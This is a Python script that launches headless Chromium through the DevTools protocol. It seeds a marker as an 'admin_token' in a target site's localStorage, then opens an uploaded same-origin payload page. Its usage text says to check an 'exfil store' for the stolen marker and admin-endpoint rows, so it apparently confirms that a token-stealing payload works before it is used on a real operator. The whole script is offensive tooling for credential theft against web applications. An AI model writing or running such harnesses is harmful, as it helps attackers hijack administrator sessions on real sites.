#!/usr/bin/env python3
"""Prove a same-origin payload fires, in a real browser, before spending an operator click.

Usage: BASE=https://target.example PAYLOAD=https://target.example/uploads/x.html \
       MARKER=TEST_TOKEN_123 python3 cdp_payload_e2e.py
Then read the exfil store and look for MARKER plus one row per admin endpoint.
"""
import json, os, subprocess, time, urllib.request
import websocket

CHROME = os.environ.get("CHROME", "/usr/bin/chromium-browser")
BASE = os.environ["BASE"]
PAYLOAD = os.environ["PAYLOAD"]
MARKER = os.environ.get("MARKER", "E2E_TOKEN_%d" % int(time.time()))
PORT = int(os.environ.get("CDP_PORT", "9223"))
PROFILE = "/tmp/cprof_e2e"

subprocess.run(["rm", "-rf", PROFILE])
p = subprocess.Popen([CHROME, "--headless=new", "--no-sandbox", "--disable-dev-shm-usage",
                      "--user-data-dir=" + PROFILE, "--remote-debugging-port=%d" % PORT,
                      "about:blank"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

ws_url = None
for _ in range(40):
    try:
        tabs = json.load(urllib.request.urlopen("http://127.0.0.1:%d/json" % PORT, timeout=2))
        for t in tabs:
            if t.get("type") == "page":
                ws_url = t["webSocketDebuggerUrl"]; break
        if ws_url: break
    except Exception:
        pass
    time.sleep(0.5)
if not ws_url:
    raise SystemExit("no CDP page target")

ws = websocket.create_connection(ws_url, timeout=30)
mid = [0]


def cmd(method, params=None, wait=1.0):
    mid[0] += 1
    ws.send(json.dumps({"id": mid[0], "method": method, "params": params or {}}))
    end = time.time() + wait
    while time.time() < end:
        try:
            msg = json.loads(ws.recv())
        except Exception:
            break
        if msg.get("id") == mid[0]:
            return msg
    return {}

cmd("Page.enable"); cmd("Runtime.enable")
cmd("Page.navigate", {"url": BASE}, wait=4); time.sleep(4)
expr = "localStorage.setItem('admin_token','%s'); localStorage.getItem('admin_token')" % MARKER
cmd("Runtime.evaluate", {"expression": expr, "returnByValue": True}, wait=2)
print("marker set:", MARKER)
cmd("Page.navigate", {"url": PAYLOAD}, wait=3)
time.sleep(12)
ws.close(); p.terminate()
print("done - now grep the exfil store for", MARKER)
